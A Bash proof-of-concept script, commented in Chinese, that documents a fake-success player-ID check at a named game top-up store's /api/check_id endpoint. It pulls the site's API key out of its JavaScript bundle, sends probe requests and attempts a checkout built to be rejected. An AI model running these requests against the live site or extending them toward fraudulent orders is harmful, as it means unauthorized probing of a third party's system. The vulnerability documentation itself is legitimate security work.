#!/bin/bash
# ============================================================================
# hsagamestore.com  POST /api/check_id  「玩家ID 校验假成功」复现
#
#   缺陷：对站点自称「无法核验」的游戏（实测 game=2238 / Bigo Live），服务端
#         对任意 player_id 一律返回 success:true + username="User Verified"，
#         且响应与 player_id 完全无关；前端 window.gcVerify 只判
#         d.success / d.username（忽略 note），于是显示绿色 ✅ 并解锁下单按钮。
#
#   边界（★必读）：不能用它建单、不能获卡。服务端 /api/guest/checkout 另有
#         一道 ID/Contact 校验，实测仍回 {"success":false,...}。
#         本条目价值 = 证明「玩家ID 真实性」这道前端门形同虚设 + 记录危害上限。
#
#   只读为主：第 4 步的 checkout 故意用 ign=Unverified 让服务端拒绝，
#   不要换成真实有效 IGN / 真实联系方式，否则可能真的建单。
# ============================================================================
set -u
BASE=${BASE:-https://hsagamestore.com}
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
C=(curl -sS --noproxy '*' -m 30 -A "$UA")
J='Content-Type: application/json'

# ---- 0) 现取 X-API-Key（勿写死；随构建轮换，不随身份变化）------------------
JS=$("${C[@]}" "$BASE/" | grep -oE '/simg/[^"]*web2\.app\.[0-9a-f]+\.js' | head -1)
echo "[*] bundle: ${JS:-<未找到>}"
"${C[@]}" "$BASE$JS" -o app.js
KEY=$(grep -oE 'API_KEY[^,;]{0,140}' app.js | grep -oE '[0-9a-f]{64}' | head -1)
[ -z "${KEY:-}" ] && KEY=$(grep -oE '[0-9a-f]{64}' app.js | sort -u | head -1)
echo "[*] X-API-Key = ${KEY:0:8}...${KEY: -4}"

# ---- 1) 四态基线：404 / 403 / 500 / 200 必须可区分，200 才是应用层真结果 ----
"${C[@]}" -o /dev/null -w '[基线] 随机路径(带key)        %{http_code} %{size_download}B\n' \
  -H "X-API-Key: $KEY" "$BASE/api/this-path-does-not-exist-998877"
"${C[@]}" -o /dev/null -w '[负控] /api/check_id 不带key   %{http_code} %{size_download}B\n' \
  -H "$J" -d '{"player_id":"1","zone_id":"","game":"2238"}' "$BASE/api/check_id"

# ---- 2) 主判据：三个不同 player_id，响应必须逐字节相同 ----------------------
for pid in 123456 123456789 999999999; do
  printf '[阳性] player_id=%-10s ' "$pid"
  "${C[@]}" -H "X-API-Key: $KEY" -H "$J" \
    -d "{\"player_id\":\"$pid\",\"zone_id\":\"\",\"game\":\"2238\"}" \
    "$BASE/api/check_id" -w ' [%{http_code}]\n'
  sleep 1.5
done
# 判据（三条同时成立）：
#   a. 三次均 HTTP 200；
#   b. body 逐字节一致（含 success:true / username:"User Verified" / region:"Global"
#      / note:"ဒီ game က ID စစ်လို့ မရပါ …"，note 意为「该游戏无法核验 ID」）；
#   c. username / region 随 player_id 变化时不成立 —— 说明真的做了核验。
# 证伪条件：任一 pid 返回 success:false 或 "ID မတွေ့ပါ" ⇒ 该 game 不属于无法核验类别。

# ---- 3) 对照扩展：可核验游戏上是否也「通吃」--------------------------------
# 从 /api/gc/prices、商品页或 /api/recent_orders 取一个站点明确支持核验的 game 码：
# curl -sS --noproxy '*' -H "X-API-Key: $KEY" "$BASE/api/gc/prices" | head -c 400
# curl ... -d '{"player_id":"1","zone_id":"","game":"<可核验game>"}' $BASE/api/check_id
# 若仍 success:true 且与 pid 无关 ⇒ 缺陷面比本条更大（全区通吃），危害等级可上调。

# ---- 4) 危害上限（必做，否则会把前端 ✅ 误判成可获卡）-----------------------
printf '[上限] POST /api/guest/checkout '
"${C[@]}" -X POST -H "X-API-Key: $KEY" \
  -F 'sku=x2-27046' -F 'game_code=2238' -F 'player_id=123456789' \
  -F 'ign=Unverified' -F 'quantity=1' -F 'price_mmk=500' \
  -F 'contact=@probe_user' -F 'pay_method=kpay' -F 'slip=@slip.jpg' \
  "$BASE/api/guest/checkout" -w ' [%{http_code}]\n'
# 期望：200 {"success":false,"message":"❌ ID / Contact မမှန်ပါ"}
# ⇒ 前端 ✅ 不是下单通行证；本缺陷不能建单、不能获卡。
# 附：同端点 game_code 传空串 → 500 Internal Server Error（空值/类型分支，别当 WAF）。

# ============================================================================
# 前端为何会放行（源码取证，非推断）—— web2.app.js 的 window.gcVerify：
#   fetch(API + "/api/check_id", {method:"POST", ..., body: JSON.stringify(
#          {player_id:id, zone_id:zn, game:G.game})})
#     .then(r=>r.json()).then(d=>{
#        if(d.success){ G.ign = d.username; G.pid = id; G.zid = zn; ...
#                       out.innerHTML = '<span ...>✅ '+esc(d.username)+'</span>'; }
#        else if(d.is_maintenance){ ... } else { out.innerHTML = '...❌ ID မတွေ့ပါ'; }
#        gcSyncGo();                       // ← 解开 gcGo / 下单按钮
#     })
# 即：唯一判据是 d.success + d.username，服务端返回的 note（"无法核验"）被完全丢弃。
#
# 常见失败原因
#   · 403 {"detail":"Access Denied. Invalid Authorization."} → 没带 key 或 key 已轮换，回第 0 步现取
#   · 404 Not Found                                   → 路径变更；随机路径做基线，404 是正常基线
#   · grep 不到 API_KEY                               → 主包改名/混淆：抓首页全部 .js，用 'X-API-Key' 或 [0-9a-f]{64} 全局搜
#   · 三个 pid 返回不同 username                       → 该 game 属于可核验类别，换 2238 或别的「不支持」game 再试
#   · checkout 回 success:true                         → ★立刻停止★ 说明已真建单（可能消耗真实卡），改为只用 IGN 明显非法的样本复测
#   · 全程 --noproxy '*' 直连；走代理易出现 -1/短包，会被误判成「端点不通」
# ============================================================================